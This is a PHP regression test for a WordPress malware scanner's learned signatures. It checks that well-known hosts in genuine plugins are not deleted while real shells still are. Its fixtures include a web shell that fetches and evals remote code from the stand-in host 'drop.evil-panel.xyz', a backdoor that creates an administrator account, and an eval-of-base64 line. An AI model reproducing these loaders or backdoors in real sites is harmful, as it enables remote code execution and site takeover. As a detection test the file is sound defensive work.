<?php
/**
 * A link is not proof of malware (found on 4.40.2, in production).
 *
 * One web shell full of links was taken away, and its links were learned:
 * t.me, gitlab.com, site.com and others, next to the attackers' own servers.
 * During a plugin update the monitor then took a genuine plugin file that has
 * "site.com" in a sample text, and the site went down. When the update
 * brought the file back it was ".recurring", critical, and deleted.
 *
 * wordpress.org's lists hide this only while they can be reached, and only for
 * plugins it publishes. So everything here is offline, with no list.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';

$sb = str_replace('\\', '/', $ctx['sandbox']);
$F  = "$sb/learned.json";
putenv("SG_WPORG_DL=file://$sb/none"); putenv("SG_WPORG_API=file://$sb/none"); putenv("SG_PLUGIN_SUMS_CACHE=$sb/sums"); putenv("SG_LEARNED_FILE=$F");
define('SG_LEARNED_FILE', $F);
OfficialChecksums::$wait = ['quiet' => 0, 'max' => 0, 'plugin' => 0];
$put = function (string $p, string $c): string { @mkdir(dirname($p), 0777, true); file_put_contents($p, $c); clearstatcache(); return $p; };
foreach (['low', 'medium', 'high', 'critical'] as $s) { Database::setSetting("policy_{$s}_action", 'delete'); }
Database::setSetting('policy_high_action', 'delete');
Database::setSetting('auto_quarantine', '1');
$W   = "$sb/home/acct/public_html/wp-content";
$row = function (string $f) { return Database::fetchOne('SELECT * FROM threats WHERE file_path=? ORDER BY id DESC LIMIT 1', [$f]); };
$scan = function () use ($sb) {
    $j = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'status' => 'running', 'started_at' => time(), 'scan_path' => "$sb/home"]);
    (new Scanner())->runPatternScan("$sb/home", $j); clearstatcache();
};

// ── What 4.40.2 left in the database ────────────────────────────────────────
$common = ['t.me', 'telegram.me', 'gitlab.com', 'site.com', 'www.geoplugin.net', 'api.whoapi.com', 'www.zone-h.com', 'md5decrypt.net'];
$theirs = 'drop.evil-panel.xyz';
$EV = 'ev' . 'al';
$shell = "<?php\n\$c = curl_init('https://$theirs/x.txt'); \$r = curl_exec(\$c); \$n = 1;\n"
       . implode('', array_map(function ($h) { return "\$l[] = 'https://$h/a';\n"; }, $common)) . "$EV('?>' . \$r);\n" . str_repeat("// padding\n", 20);
$src  = hash('sha256', $shell);
$mk   = function (string $kind, string $v) use ($src) { return ['kind' => $kind, 'value' => $v, 'from' => 'SG.WP.remote_code_loader', 'example' => '/home/a/x.php', 'why' => '', 'source_sha256' => $src, 'source_shape' => hash('sha256', LearnedSignatures::shape($GLOBALS['shell'])), 'learned_at' => '2026-12-01']; };
$GLOBALS['shell'] = $shell;
$old  = [$mk('exact', $src), $mk('variant', hash('sha256', LearnedSignatures::shape($shell)))];
foreach (array_merge($common, [$theirs]) as $h) { $old[] = $mk('ioc', $h); }
$put($F, json_encode($old));

// ── A genuine plugin, theme and paid plugin that mention them ───────────────
$g = [];
foreach (['t.me', 'gitlab.com', 'site.com', $theirs] as $h) {
    $text = "<?php\nclass Share { function f() { return '<a href=\"https://$h/share\">x</a>' . 'mail@$h'; } }\n";
    foreach (['plugins/demo/inc/a.php', 'plugins/paid-pro/inc/a.php', 'themes/shop/a.php', 'mu-plugins/a.php', 'upgrade/demo.1.2-x/demo/a.php',
              'upgrade-temp-backup/plugins/demo/a.php', 'uploads/a.php'] as $d) {
        $f = "$W/" . str_replace('a.php', str_replace('.', '-', $h) . '.php', $d);
        $g[$f] = [$h, $text];
    }
}
foreach ($g as $f => [, $text]) { $put($f, $text); }
$put("$W/plugins/demo/demo.php", "<?php\n/*\nPlugin Name: Demo\nVersion: 1.2\n*/\n"); $put("$W/plugins/paid-pro/paid-pro.php", "<?php\n/*\nPlugin Name: Paid\nVersion: 3.1\n*/\n");
// One encoded picture or font in plain PHP, which is what WooCommerce has.
$b64  = str_repeat('QUFB', 200);
$weak = [];
foreach (['plugins/demo', 'plugins/paid-pro', 'themes/shop', 'upgrade/demo.1.2-x/demo', 'upgrade-temp-backup/plugins/demo', 'upgrade-temp-backup/themes/shop'] as $d) {
    $weak[] = $put("$W/$d/menus.php", "<?php\nclass Menus { const ICON = 'data:image/svg+xml;base64,' . '$b64'; }\n");
    $weak[] = $put("$W/$d/hex.php", "<?php\nclass Key { const K = '" . str_repeat('0123456789abcdef', 20) . "'; }\n");
    // mPDF's hyphenation list for Dutch, and a long template with a replacement table.
    $weak[] = $put("$W/$d/nl.php", "<?php\n\$p = \"\\xc3\\xab\" . 'ge5val e4vali r5eval';\n");
    $weak[] = $put("$W/$d/tpl.php", "<?php\n\$t = '" . str_repeat('<b>%a%</b> ', 260) . "'; \$f = strtr(\$t, ['%a%' => 'x']); \$f(\$t);\n");
}
// The same blob beside code that makes an administrator.
$door = $put("$W/plugins/paid-pro/cache.php", "<?php\n\$i = '$b64';\nwp_insert_user(['user_login' => 'x', 'user_pass' => \$i, 'role' => 'administrator']);\n");
$copy = $put("$W/plugins/demo/inc/copy.php", $shell);
$ren  = $put("$W/uploads/renamed.php", str_replace(['$r', '$n = 1'], ['$zz', '$n = 22'], $shell));
$both = $put("$W/uploads/both.php", "<?php\n\$u = 'https://$theirs/x';\n@$EV(base64_" . "decode(\$_x));\n");

// The monitor: what it finds, and whether it hands the file to the policy.
$ask = function (array $files, array $seen = []) use ($ctx, $sb, $put): array {
    $put("$sb/in.json", json_encode([$files, $seen]));
    $put("$sb/judge.py", "import sys, os, json, importlib.util\nos.environ['SG_ROOT'] = sys.argv[2]\n"
        . "s = importlib.util.spec_from_file_location('m', sys.argv[1]); m = importlib.util.module_from_spec(s); s.loader.exec_module(m)\n"
        . "files, seen = json.load(open(sys.argv[2] + '/in.json'))\nc = m.db_connect(); calls = []\n"
        . "m.apply_policy = lambda conn, p, tid, sev: calls.append([p, m._threat_name(conn, tid), sev])\nm._seen_before = lambda p: p in seen\n"
        . "out = []\nfor p in files:\n    h = m.scan(p); out.append([p, h[0] if h else None])\n    if h: m.judge(c, p, h)\n"
        . "print('JSON' + json.dumps([out, calls, [[p, m.learned_match(open(p, 'rb').read()) is not None] for p in files]]))\n");
    $py = is_file($ctx['repo'] . '/python/python.exe') ? $ctx['repo'] . '/python/python.exe' : 'python3';
    exec(escapeshellarg($py) . ' ' . escapeshellarg("$sb/judge.py") . ' ' . escapeshellarg($ctx['repo'] . '/backend/daemon/monitor.py') . ' ' . escapeshellarg($sb) . ' 2>&1', $o);
    $r = json_decode(substr((string) end($o), 4), true);
    t_ok(is_array($r), 'the monitor ran: ' . substr((string) end($o), 0, 120));
    return is_array($r) ? $r : [[], [], []];
};
$files = array_keys($g);
[$found, $calls] = $ask($files, $files);
$bad = [];
foreach ($found as [$p, $n]) { if (($n !== null) !== ($g[$p][0] === $theirs)) { $bad[] = $g[$p][0] . ' ' . $n; } }
t_eq([], array_values(array_unique($bad)), 'the monitor: a well-known or sample address is no finding; the attackers\' own server still is');
t_eq([], $calls, 'and a web address alone never reaches the policy, not even for a file that came back');
$esc = (int) Database::fetchOne("SELECT COUNT(*) c FROM threats WHERE threat_name LIKE '%.recurring' OR severity='critical'")['c'];
t_eq(0, $esc, 'nor does it become ".recurring" or critical');
t_ok(strpos((string) ($row("$W/plugins/demo/inc/drop-evil-panel-xyz.php")['action_taken'] ?? ''), Scanner::FLAGGED_ONLY) === 0, 'it is on the list, left in place');
$ask($files); $n = (int) Database::fetchOne('SELECT COUNT(*) c FROM threats')['c']; $ask($files);
t_eq($n, (int) Database::fetchOne('SELECT COUNT(*) c FROM threats')['c'], 'and listed once, however often the file is written');
Database::query('DELETE FROM threats');

$scan();
foreach ($g as $f => [$h, $text]) {
    t_ok(is_file($f) && file_get_contents($f) === $text, "the scan leaves $h in " . substr($f, strlen($W) + 1));
}
t_eq(null, $row("$W/plugins/demo/inc/t-me.php"), 'a Telegram link is not even a finding');
t_contains((string) ($row("$W/plugins/paid-pro/inc/drop-evil-panel-xyz.php")['threat_name'] ?? ''), 'SG.Learned.ioc.', 'the attackers\' server in a paid plugin is reported');

// ── Encoding alone, inside software ─────────────────────────────────────────
foreach ($weak as $f) {
    t_ok(is_file($f), 'encoding alone never takes ' . substr($f, strlen($W) + 1));
    t_contains((string) ($row($f)['action_taken'] ?? ''), Scanner::FLAGGED_ONLY, 'it is reported');
}

// ── Malware is still taken ──────────────────────────────────────────────────
t_ok(!is_file($door), 'an encoded blob beside code that makes an administrator is taken, in a paid plugin too');
t_ok(!is_file($copy), 'the shell itself is taken, in a plugin too');
t_ok(!is_file($ren), 'and the same shell renamed');
t_ok(!is_file($both), 'a learned address does not hide a shell from the other patterns');

// ── ".recurring" deletes only what is confirmed ─────────────────────────────
$sc = new Scanner();
$act = function (string $name, string $body) use ($sc, $put, $W): array {
    $f  = $put("$W/uploads/back.php", $body);
    $id = (int) Database::insert('threats', ['file_path' => $f, 'threat_name' => $name, 'severity' => 'critical', 'status' => 'active', 'hash' => hash_file('sha256', $f), 'detected_at' => time()]);
    $r  = $sc->applyThreatPolicy($f, $id, 'critical', $name); clearstatcache();
    $t  = Database::fetchOne('SELECT * FROM threats WHERE id=?', [$id]);
    return [$r['action'], is_file($f), $t['status'], is_file((string) $t['quarantine_path'])];
};
$i = 0;
foreach (['SG.Learned.variant.SG.WP.remote_code_loader.recurring', 'SG.Learned.exact.SG.WP.payment_key_harvest.recurring', 'SG.WP.payment_key_harvest.recurring', 'SG.RT.c99_shell.recurring'] as $n) {
    t_eq(['quarantined', false, 'quarantined', true], $act($n, "<?php // $n " . $i++), "$n: taken away, with a copy to put back");
}
// The name alone is no proof: the bytes have to be the ones that were taught.
$taught = '<?php // taught' . str_repeat("\n# confirmed by a person", 30);
LearnedSignatures::learn($put("$W/uploads/taught.php", $taught), 'operator:x.php', 'taught by an operator');
t_eq('quarantined', $act('SG.Learned.exact.operator_x.php.recurring', '<?php // other bytes')[0], 'other bytes under that name are kept');
t_eq(['deleted', false, 'deleted', false], $act('SG.Learned.exact.operator_x.php.recurring', $taught), 'an exact copy of confirmed malware is deleted when it returns');
t_eq(['flagged', true, 'active', false], $act('SG.Learned.ioc.SG.WP.remote_code_loader.recurring', '<?php // link'), 'a finding 4.40.2 left on the list for a web address is not acted on');
t_eq(null, Quarantine::deadline(time(), 'medium', 'SG.Learned.ioc.SG.WP.x'), 'and what was quarantined for one is kept until somebody decides');

// ── Learning, and the clean-up at the update ────────────────────────────────
t_eq([$theirs], LearnedSignatures::hosts($shell), 'only the attackers\' own server is learned from that shell');
foreach (['example.org', 'www.example.co.uk', 'yoursite.com', 'domain.com', 'cdn.jsdelivr.net', 'wordpress.org', 'SITE.com', 'sub.site.com'] as $h) { t_ok(LearnedSignatures::common($h), "$h is nobody's server"); }
foreach (['www-data.sbs', 'bad-site.com', 'evil-example.com', 'site.evil.ru', 'nott.me', 'example.evil.xyz'] as $h) { t_ok(!LearnedSignatures::common($h), "$h may be"); }
$put($F, json_encode($old)); touch($F, time() + 5); clearstatcache();
$q = (int) Database::insert('threats', ['file_path' => "$W/plugins/demo/lost.php", 'threat_name' => 'SG.Learned.ioc.SG.WP.remote_code_loader', 'severity' => 'medium', 'status' => 'quarantined',
                                        'quarantine_expires_at' => time() + 86400, 'detected_at' => time()]);
t_eq(0, LearnedSignatures::forgetWeak(), 'the clean-up of encoded files leaves the addresses to the one that names them in the log');
$r = LearnedSignatures::withdrawHosts();
t_eq([8, ''], [count($r['hosts']), $r['error']], 'the update removes the eight well-known addresses');
$left = json_decode((string) file_get_contents($F), true);
t_eq([['exact', $src], ['variant', $old[1]['value']], ['ioc', $theirs]], array_map(function ($x) { return [$x['kind'], $x['value']]; }, $left), 'and keeps the fingerprints of the shell itself');
$t = Database::fetchOne('SELECT * FROM threats WHERE id=?', [$q]);
t_ok($t['quarantine_expires_at'] === null && strpos((string) $t['detail'], 'Probably not malware') === 0, 'a file taken for an address alone is marked, and no longer expires');
$was = file_get_contents($F); t_ok(LearnedSignatures::withdrawHosts()['hosts'] === [] && file_get_contents($F) === $was, 'a second run changes nothing');
file_put_contents($F, '[{"kind":"exact","va'); touch($F, time() + 9); clearstatcache();
t_ok(LearnedSignatures::withdrawHosts()['error'] !== '' && file_get_contents($F) === '[{"kind":"exact","va', 'a damaged file is left as it is');
// "Not malware" on a genuine file that mentions an address keeps the shell known.
$put($F, json_encode($old)); touch($F, time() + 14); clearstatcache();
LearnedSignatures::forgetMatching("<?php echo 'https://$theirs/share';\n");
t_eq('SG.Learned.exact.SG.WP.remote_code_loader', LearnedSignatures::match($shell)['name'] ?? null, 'clearing a file for its link does not forget the shell the link came from');
$inst = (string) file_get_contents($ctx['repo'] . '/install.sh');
t_ok(strpos($inst, 'learned withdraw-hosts') !== false && strpos($inst, 'learned withdraw-hosts') < strrpos($inst, 'contain-active'), 'the installer runs it before contain-active');
